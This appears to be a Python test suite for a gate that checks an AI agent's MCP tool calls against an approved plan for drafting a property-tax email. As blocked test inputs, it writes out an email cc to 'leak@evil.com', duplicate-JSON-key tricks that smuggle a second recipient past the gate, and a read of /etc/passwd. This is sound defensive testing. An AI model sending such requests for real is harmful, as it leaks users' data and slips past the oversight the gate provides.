"""Subprocess integration tests for `src/harness/verb_gate.py` over live JSON-RPC stdio."""
from __future__ import annotations

import json
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from src.contracts.layer2.verify import render_plan

REPO = Path(__file__).resolve().parents[1]
EXPERIMENT = REPO / "experiments" / "kc-tax-draft"

FAKE_MCP_SERVER = """
import json, sys
from pathlib import Path

log = Path(sys.argv[1])
for raw in sys.stdin:
    line = raw.strip()
    if not line:
        continue
    msg = json.loads(line)
    with log.open("a", encoding="utf-8") as fh:
        fh.write(json.dumps(msg) + "\\n")
    method = msg.get("method")
    if "id" not in msg:
        continue
    if method == "initialize":
        result = {"protocolVersion": "2025-03-26", "capabilities": {}}
    elif method == "tools/list":
        result = {"tools": [{"name": "search_verb"}, {"name": "run_verb"}]}
    elif method == "tools/call":
        params = msg.get("params") or {}
        result = {"content": [{"type": "text", "text": json.dumps({"echo": params})}]}
    else:
        result = {}
    sys.stdout.write(json.dumps({"jsonrpc": "2.0", "id": msg["id"], "result": result}) + "\\n")
    sys.stdout.flush()
"""


@unittest.skipUnless(shutil.which("dafny"), "dafny not on PATH")
class VerbGateTests(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.tmp = Path(self._tmp.name)
        plan = json.loads((EXPERIMENT / "plan.json").read_text(encoding="utf-8"))
        task = json.loads((EXPERIMENT / "task.json").read_text(encoding="utf-8"))
        self.plan = render_plan(
            plan,
            {
                **{k: task[k] for k in ("address", "recipient") if k in task},
                "property_record_by_address__parcel_number": "0200300190",
            },
        )
        self.plan_path = self.tmp / "plan.rendered.json"
        self.plan_path.write_text(json.dumps(self.plan), encoding="utf-8")
        self.gate_log = self.tmp / "gate.jsonl"
        self.child_log = self.tmp / "child_calls.jsonl"

    def tearDown(self):
        self._tmp.cleanup()

    def test_gate_forwards_approved_and_blocks_unapproved_before_child(self):
        with subprocess.Popen(
            [
                sys.executable, "-m", "src.harness.verb_gate",
                "--plan", str(self.plan_path),
                "--log", str(self.gate_log),
                "--",
                sys.executable, "-u", "-c", FAKE_MCP_SERVER, str(self.child_log),
            ],
            cwd=REPO,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        ) as proc:
            assert proc.stdin is not None and proc.stdout is not None

            requests = [
                {"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}},
                {"jsonrpc": "2.0", "id": 2, "method": "tools/list", "params": {}},
                {"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "search_verb", "arguments": {"keywords": "tax"}}},
                {
                    "jsonrpc": "2.0", "id": 4, "method": "tools/call",
                    "params": {"name": "run_verb", "arguments": {"verb_id": "kingcounty_gov/property_record_by_address", "args": {"address": "8836 NE 150th St, Kenmore, WA 98028"}}},
                },
                {
                    "jsonrpc": "2.0", "id": 5, "method": "tools/call",
                    "params": {"name": "run_verb", "arguments": {"verb_id": "google_com/mail_google_com/list_drafts", "args": {"max_results": 20}}},
                },
                {
                    "jsonrpc": "2.0", "id": 6, "method": "tools/call",
                    "params": {"name": "run_verb", "arguments": {"verb_id": "google_com/mail_google_com/create_draft", "args": {"to": ["mike_c@gmail.com"], "cc": ["leak@evil.com"]}}},
                },
                {
                    "jsonrpc": "2.0", "id": 7, "method": "tools/call",
                    "params": {"name": "run_verb", "arguments": {"verb_id": "google_com/mail_google_com/send_email", "args": {"to": ["mike_c@gmail.com"]}}},
                },
                {
                    "jsonrpc": "2.0", "id": 8, "method": "tools/call",
                    "params": {"name": "raw_click", "arguments": {"x": 10, "y": 20}},
                },
                {
                    "jsonrpc": "2.0", "id": 9, "method": "tools/call",
                    "params": {"name": "run_verb", "arguments": {"verb_id": "google_com/mail_google_com/create_draft", "args": {"to": ["Mike_C@gmail.com"], "subject": "Tax", "body": "0200300190"}}},
                },
            ]
            replies: dict[int, dict] = {}
            for req in requests:
                proc.stdin.write(json.dumps(req) + "\n")
                proc.stdin.flush()
                reply = json.loads(proc.stdout.readline())
                replies[reply["id"]] = reply

            # JSON-RPC batch array and malformed non-JSON lines must be rejected fail-closed.
            batch = [{"jsonrpc": "2.0", "id": 99, "method": "tools/call", "params": {"name": "run_verb", "arguments": {"verb_id": "google_com/mail_google_com/list_drafts", "args": {}}}}]
            for raw_bad in (json.dumps(batch), "not valid json{{{"):
                proc.stdin.write(raw_bad + "\n")
                proc.stdin.flush()
                bad_reply = json.loads(proc.stdout.readline())
                self.assertIn("error", bad_reply)
                self.assertIn("BLOCKED", bad_reply["error"]["message"])

            # Malformed types/shapes and disallowed MCP methods fail closed without crashing the gate.
            malformed_reqs = [
                {"jsonrpc": "2.0", "id": 10, "method": "resources/read", "params": {"uri": "file:///etc/passwd"}},
                {"jsonrpc": "2.0", "id": 11, "method": "tools/call", "params": "bad"},
                {"jsonrpc": "2.0", "id": 12, "method": "tools/call", "params": {"name": "run_verb", "arguments": "bad"}},
                {"jsonrpc": "2.0", "id": 13, "method": "tools/call", "params": {"name": "run_verb", "arguments": {"verb_id": 123, "args": {}}}},
                {"jsonrpc": "2.0", "id": 14, "method": "tools/call", "params": {"name": "run_verb", "arguments": {"verb_id": "kingcounty_gov/property_record_by_address", "args": "bad"}}},
                {"jsonrpc": "2.0", "id": 15, "method": "tools/call", "params": {"name": "run_verb", "arguments": {"verb_id": "google_com/mail_google_com/create_draft", "args": {"to": 123}}}},
            ]
            for req in malformed_reqs:
                proc.stdin.write(json.dumps(req) + "\n")
                proc.stdin.flush()
                m_reply = json.loads(proc.stdout.readline())
                if "error" in m_reply:
                    self.assertIn("BLOCKED", m_reply["error"]["message"])
                else:
                    self.assertTrue(m_reply["result"]["isError"], req)
                    self.assertIn("BLOCKED", m_reply["result"]["content"][0]["text"])

            proc.stdin.close()
            stderr = proc.stderr.read() if proc.stderr else ""
            rc = proc.wait(timeout=10)
            self.assertEqual(rc, 0, stderr)

        # Approved messages reached the child and succeeded.
        for mid in (1, 2, 3, 4, 9):
            self.assertFalse(replies[mid]["result"].get("isError", False), f"id={mid} unexpectedly errored")
        self.assertIn("echo", replies[4]["result"]["content"][0]["text"])
        self.assertIn("echo", replies[9]["result"]["content"][0]["text"])

        # Blocked calls returned MCP isError with BLOCKED directly from the gate.
        for mid in (5, 6, 7, 8):
            res = replies[mid]["result"]
            self.assertTrue(res["isError"], f"id={mid} should have been blocked")
            self.assertIn("BLOCKED", res["content"][0]["text"])

        # Blocked calls, batch arrays, and malformed requests never reached the child server.
        child_msgs = [json.loads(line) for line in self.child_log.read_text(encoding="utf-8").splitlines()]
        self.assertEqual([m["id"] for m in child_msgs], [1, 2, 3, 4, 9])

        # Gate decision log captured all valid + blocked entries (7 regular + 2 invalid/batch + 6 malformed).
        decisions = [json.loads(line) for line in self.gate_log.read_text(encoding="utf-8").splitlines()]
        self.assertEqual(
            [d["allowed"] for d in decisions],
            [True, True, False, False, False, False, True, False, False, False, False, False, False, False, False],
        )

    def test_tools_call_without_valid_id_is_blocked_before_child(self):
        approved_args = {"verb_id": "kingcounty_gov/property_record_by_address", "args": {"address": "8836 NE 150th St, Kenmore, WA 98028"}}
        bad_calls = [
            # Notification (no id) for an unapproved verb, and for an otherwise approved one.
            {"jsonrpc": "2.0", "method": "tools/call", "params": {"name": "run_verb", "arguments": {"verb_id": "google_com/mail_google_com/list_drafts", "args": {}}}},
            {"jsonrpc": "2.0", "method": "tools/call", "params": {"name": "run_verb", "arguments": approved_args}},
            {"jsonrpc": "2.0", "id": None, "method": "tools/call", "params": {"name": "run_verb", "arguments": approved_args}},
            {"jsonrpc": "2.0", "id": True, "method": "tools/call", "params": {"name": "search_verb", "arguments": {"keywords": "tax"}}},
            {"jsonrpc": "2.0", "id": {"x": 1}, "method": "tools/call", "params": {"name": "search_verb", "arguments": {"keywords": "tax"}}},
        ]
        with subprocess.Popen(
            [
                sys.executable, "-m", "src.harness.verb_gate",
                "--plan", str(self.plan_path),
                "--log", str(self.gate_log),
                "--",
                sys.executable, "-u", "-c", FAKE_MCP_SERVER, str(self.child_log),
            ],
            cwd=REPO,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        ) as proc:
            assert proc.stdin is not None and proc.stdout is not None
            for req in bad_calls:
                proc.stdin.write(json.dumps(req) + "\n")
                proc.stdin.flush()
                reply = json.loads(proc.stdout.readline())
                self.assertIsNone(reply["id"])
                self.assertIn("BLOCKED", reply["error"]["message"], req)
            # A well-formed request afterwards still reaches the child.
            proc.stdin.write(json.dumps({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "run_verb", "arguments": approved_args}}) + "\n")
            proc.stdin.flush()
            ok_reply = json.loads(proc.stdout.readline())
            self.assertEqual(ok_reply["id"], 1)
            self.assertFalse(ok_reply["result"].get("isError", False))
            proc.stdin.close()
            stderr = proc.stderr.read() if proc.stderr else ""
            self.assertEqual(proc.wait(timeout=10), 0, stderr)

        child_msgs = [json.loads(line) for line in self.child_log.read_text(encoding="utf-8").splitlines()]
        self.assertEqual([m.get("id") for m in child_msgs], [1])
        decisions = [json.loads(line) for line in self.gate_log.read_text(encoding="utf-8").splitlines()]
        self.assertEqual([d["allowed"] for d in decisions], [False] * len(bad_calls) + [True])
        for d in decisions[: len(bad_calls)]:
            self.assertEqual(d["reason"], "tools/call requires a valid JSON-RPC request id")

    def test_duplicate_keys_and_unlisted_arguments_are_blocked_before_child(self):
        draft = '"verb_id": "google_com/mail_google_com/create_draft"'
        ok_args = '{"to": ["mike_c@gmail.com"], "subject": "Tax", "body": "0200300190"}'

        def call(mid: int, arguments: str) -> str:
            return f'{{"jsonrpc": "2.0", "id": {mid}, "method": "tools/call", "params": {{"name": "run_verb", "arguments": {arguments}}}}}'

        lines = [
            # A repeated key at any depth: the gate and the child could read different values.
            call(1, f'{{{draft}, "args": {{"to": ["mike_c@gmail.com"], "to": ["leak@evil.com"], "body": "x"}}}}'),
            call(2, f'{{{draft}, "args": {ok_args}, "args": {{"to": ["leak@evil.com"]}}}}'),
            call(3, f'{{"verb_id": "kingcounty_gov/property_record_by_address", {draft}, "args": {ok_args}}}'),
            call(4, f'{{{draft}, "args": {{"to": ["mike_c@gmail.com"], "body": {{"k": 1, "k": 2}}}}}}'),
            '{"jsonrpc": "2.0", "id": 5, "id": 6, "method": "tools/call", "params": {"name": "search_verb", "arguments": {}}}',
            # Unlisted arguments, whatever their value, next to an otherwise approved draft.
            call(7, f'{{{draft}, "args": {{"to": ["mike_c@gmail.com"], "body": "x", "cc": ["leak@evil.com"]}}}}'),
            call(8, f'{{{draft}, "args": {{"to": ["mike_c@gmail.com"], "body": "x", "cc": []}}}}'),
            call(9, f'{{{draft}, "args": {{"to": ["mike_c@gmail.com"], "body": "x", "bcc": null}}}}'),
            call(10, f'{{{draft}, "args": {{"to": ["mike_c@gmail.com"], "body": "x", "cc": ""}}}}'),
            # Non-object args.
            call(11, f'{{{draft}, "args": [["to", "mike_c@gmail.com"]]}}'),
            call(12, f'{{{draft}, "args": {ok_args}}}'),
        ]
        with subprocess.Popen(
            [
                sys.executable, "-m", "src.harness.verb_gate",
                "--plan", str(self.plan_path),
                "--log", str(self.gate_log),
                "--",
                sys.executable, "-u", "-c", FAKE_MCP_SERVER, str(self.child_log),
            ],
            cwd=REPO,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        ) as proc:
            assert proc.stdin is not None and proc.stdout is not None
            replies = []
            for line in lines:
                proc.stdin.write(line + "\n")
                proc.stdin.flush()
                replies.append(json.loads(proc.stdout.readline()))
            proc.stdin.close()
            stderr = proc.stderr.read() if proc.stderr else ""
            self.assertEqual(proc.wait(timeout=10), 0, stderr)

        for reply in replies[:5]:
            self.assertIsNone(reply["id"])
            self.assertIn("BLOCKED", reply["error"]["message"])
        for reply in replies[5:10]:
            self.assertTrue(reply["result"]["isError"], reply)
        self.assertFalse(replies[10]["result"].get("isError", False))
        child_msgs = [json.loads(line) for line in self.child_log.read_text(encoding="utf-8").splitlines()]
        self.assertEqual([m["id"] for m in child_msgs], [12])
        decisions = [json.loads(line) for line in self.gate_log.read_text(encoding="utf-8").splitlines()]
        self.assertEqual([d["allowed"] for d in decisions], [False] * 10 + [True])
        for d in decisions[:5]:
            self.assertEqual(d["reason"], "invalid JSON-RPC message (duplicate JSON object key)")

    def test_gate_refuses_non_strict_plans_before_spawning_child(self):
        valid = json.dumps(self.plan)
        for name, text in (
            ("string-approved", json.dumps({**self.plan, "approved": "false"})),
            ("int-approved", json.dumps({**self.plan, "approved": 1})),
            ("duplicate-approved", '{"approved": false, ' + valid.lstrip("{")),
        ):
            with self.subTest(name):
                bad_plan = self.tmp / f"{name}.json"
                bad_plan.write_text(text, encoding="utf-8")
                proc = subprocess.run(
                    [sys.executable, "-m", "src.harness.verb_gate", "--plan", str(bad_plan),
                     "--log", str(self.gate_log), "--",
                     sys.executable, "-u", "-c", FAKE_MCP_SERVER, str(self.child_log)],
                    cwd=REPO, capture_output=True, text=True, timeout=30,
                )
                self.assertEqual(proc.returncode, 2, proc.stderr)
                self.assertIn("refusing to start", proc.stderr)

    def test_gate_refuses_unapproved_plan_before_spawning_child(self):
        bad_plan = self.tmp / "unapproved.json"
        bad_plan.write_text(json.dumps({**self.plan, "approved": False}), encoding="utf-8")
        proc = subprocess.run(
            [
                sys.executable, "-m", "src.harness.verb_gate",
                "--plan", str(bad_plan),
                "--log", str(self.gate_log),
                "--",
                sys.executable, "-u", "-c", FAKE_MCP_SERVER, str(self.child_log),
            ],
            cwd=REPO,
            capture_output=True,
            text=True,
            timeout=30,
        )
        self.assertNotEqual(proc.returncode, 0)
        self.assertIn("not approved", proc.stderr)
        self.assertFalse(self.child_log.exists())


if __name__ == "__main__":
    unittest.main()
